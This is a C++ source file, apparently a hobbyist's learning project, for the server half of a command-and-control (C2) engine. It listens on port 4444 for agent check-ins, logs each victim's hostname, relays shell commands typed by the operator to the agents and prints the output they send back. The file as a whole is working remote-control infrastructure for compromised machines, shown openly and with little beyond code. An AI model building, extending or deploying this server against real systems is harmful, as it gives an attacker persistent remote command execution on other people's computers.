//this is the server side of the c2 engine crazy right
//listens for the agents check-ins, prints the hostname, sends noop back

#ifdef _WIN32
    #include <winsock2.h>
    #include <ws2tcpip.h>
#else
    #include <sys/socket.h>
    #include <arpa/inet.h>
    #include <unistd.h>
    #include <sys/select.h>
#endif

#include <cstdio>
#include <cstring>
#include "net.h"


static const uint16_t LISTEN_PORT = 4444;

//--Pending_task--------------------------------------------
//Holds the next command to send to the agent
//Empty string = nothing queued = send NOOP
//Max of 512 bytes - enough for any shell command

static char pending_task[512] = {0};

//platform_int()---------------------------------------------
bool platform_init(){
#ifdef _WIN32
    WSAData wsa;
    if (WSAStartup(MAKEWORD(2,2), &wsa) != 0)
    {
        printf("[!] WSAStartup failed\n");
        return false;
    }
#endif
    return true;
}

void platform_close_socket(socket_t sock){
    #ifdef _WIN32
        closesocket(sock);
    #else
        close(sock);
    #endif
}

//handle_client------------------------------------------------
//called once per agent connection
//Reads one frame, Handles it, sends a response, closes the connection

void handle_client(socket_t client, const char* client_ip){
    printf("[+] connection from %s\n", client_ip);

    MsgType msg_type;
    uint8_t* buf = nullptr;
    uint32_t len = 0;

    //Read ine frame from one agent
    if (!recv_frame(client, msg_type, buf, len))
    {
        printf("[!] recv_frame failed from %s\n", client_ip);
        platform_close_socket(client);
        return;
    }
    
    //dispatch on what we need

    switch (msg_type)
    {
    case MsgType::CHECKIN:
        //buf contains the hostname string, len is the length
        //It is NOT Null terminated \0 - we print exactly len bytes
        printf("[+] CHECKIN from %s - hostname: %.*s\n", client_ip, (int)len, (char*)buf); //so basically the useless gibberish you see %.*s means something useful 
        //what it does it make sure that when the program is printing the hostname it doesn't print all those extra garbage in your ram :) trash analogy i know
        delete [] buf;
        buf = nullptr;
        if (pending_task[0] != '\0')
        {
            //we have a task - send it
            uint32_t task_len = (uint32_t)strlen(pending_task);
            printf("[*] Sending task: %s\n", pending_task);

            if (!send_frame(client, MsgType::TASK, pending_task, task_len))
            {
                printf("[!]Failed to send task\n");
                platform_close_socket(client);
                return;
            }
            //wait for result
            MsgType result_type;
            uint8_t* result_buf = nullptr;
            uint32_t result_len = 0;

            if (!recv_frame(client, result_type,result_buf,result_len))
            {
                printf("[!] Failed to receive RESULT\n");
                platform_close_socket(client);
                return;
            }
            if (result_type  == MsgType::RESULT)
            {
                printf("[*] Result: \n%.*s\n", (int)result_len, (char*)result_buf);
            }
            delete[]result_buf;
            memset(pending_task, 0, sizeof(pending_task));
            
        }else
        {
            //No task - send NOOP
            if (!send_frame(client, MsgType::NOOP, nullptr, 0))
            {
                printf("[!]Failed to send NOOP \n");
            }else
            {
                printf("[+] NOOP sent \n");
            }
            
        }
        break;
    case MsgType::TASK:
        //Agent is sending command output
        printf("[*]RESULT from %s:\n%.*s\n", client_ip, (int)len, (char*)buf);
        break;
    default:
        printf("[!] Unknown message type: 0x%02x\n", (uint8_t)msg_type);
        break;
    }
    //Always free the buffer recv_frame allocated 
    //i said this before no GC is crazy
    //with great power comes great responsibility type shi
    delete[]buf;
    platform_close_socket(client);
}

//sorry for all this demarcations it's good for code readability
//main-----------------------------------------------
int main(){
    if (!platform_init()) return 1; //doing this does absolutely nothing you can write the if/else statement in another way if you feel like

    //create a listening socket
    socket_t listener = socket(AF_INET, SOCK_STREAM, 0);
    if (listener == INVALID_SOCK)
    {
        printf("[!] socket() failed\n");
        return 1;
    }
    
    //SO_REUSEADDR - if the server crashes and restarts, the port is still in TIME_WAIT state and bind() would fail without option
    //This tells the OS: "let us reuse the port immediately"

    int opt = 1;
    setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, (const char*)&opt, sizeof(opt));

    //bind - attach the socket to a local port
    struct sockaddr_in addr;
    memset(&addr,0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(LISTEN_PORT);
    addr.sin_addr.s_addr = INADDR_ANY; //Accept connection on the interface

    if (bind(listener, (struct sockaddr*)&addr, sizeof(addr)) != 0)
    {
        printf("[!] bind() failed - is port %d already in use?\n", LISTEN_PORT);
        platform_close_socket(listener);
        return 1;
    }
    
    //listen - mark the socket as passive (accepting connections)
    //The '5' is the backlog - how many pending connections the OS queues
    //before refusing new ones. 5 is fine for a single agent test

    if (listen(listener, 5) != 0)
    {
        printf("[!] listen() failed\n");
        platform_close_socket(listener);
        return 1;
    }
    
    printf("[*] Server listening on port %d\n", LISTEN_PORT);

    //Accept loop - runs forever, handles one Agent at a time
    //main select loop

    while (true)
    {
       //rebuild the fd_set every iteration - select() modifies it in place
       fd_set readfds;
       FD_ZERO(&readfds); // 
       FD_SET(listener, &readfds); //watch for agent connections

    #ifndef _WIN32
        FD_SET(STDIN_FILENO, &readfds); //watch for operator output
        //STDIN_FILENO = 0 (the keyboard)
        //wow so windows being windows does not allow select() to work reliably 
        
        int nfds = listener + 1; //select() needs highest fd + 1;
    #endif
        //Timeout:wake up every 5 seconds even if nothing happens
        //without timeout, select() blocks forever if no agent connects

        struct timeval tv;
        tv.tv_sec = 5;
        tv.tv_usec = 0;
    
    #ifdef _WIN32
        int ready = select((int)listener + 1, &readfds, nullptr, nullptr, &tv);
    #else 
        int ready = select(nfds, &readfds, nullptr, nullptr, &tv);
    #endif
        
        if(ready < 0){
            printf("[!] select() error\n");
            break;
        }

        if(ready == 0){
            //Timeout -- Nothing happened, loop again
            //Good place to print the heartbeat
            printf("[!] Heartbeat timed out..... Waiting..");
            continue;
        }

    //---------check if the operator typed a command---------------------------------------
    #ifndef _WIN32
        if (FD_ISSET(STDIN_FILENO, &readfds))
        {
            //fgets reads one line from stdin including newline
            char input[512] = {0};
            if (fgets(input , sizeof(input), stdin))
            {
                //Strip the trailing newline fgets leaves in
                //strcspn returns the index of the first \n or \r

                // Strip ALL trailing whitespace — newlines, carriage returns, spaces
            size_t end = strlen(input);
            while (end > 0 && (input[end-1] == '\n' || input[end-1] == '\r' || input[end-1] == ' ')) {
            input[--end] = '\0';
            }    
            }
            if (input[0] != '\0') 
                {
                    strncpy(pending_task,input, sizeof(pending_task) - 1);
                    printf("[*] Task queued: \"%s\"\n", pending_task);
                    printf("[*] Waiting for agent to check in.....\n");
                }
                
            
        }
    #endif
        //--Check if an agent is connecting----------------------
        if(FD_ISSET(listener, &readfds)){
            struct sockaddr_in client_addr;
            socklen_t client_len = sizeof(client_addr);

            socket_t client = accept(listener, (struct sockaddr*)&client_addr, &client_len);
            if (client == INVALID_SOCK)
            {
                printf("[!] accept() failed\n");
                continue;
            }
            char client_ip[INET_ADDRSTRLEN];
            inet_ntop(AF_INET, &client_addr.sin_addr, client_ip, sizeof(client_ip));

            handle_client(client, client_ip);

        }
        
    }
    platform_close_socket(listener);
    return 0;
}
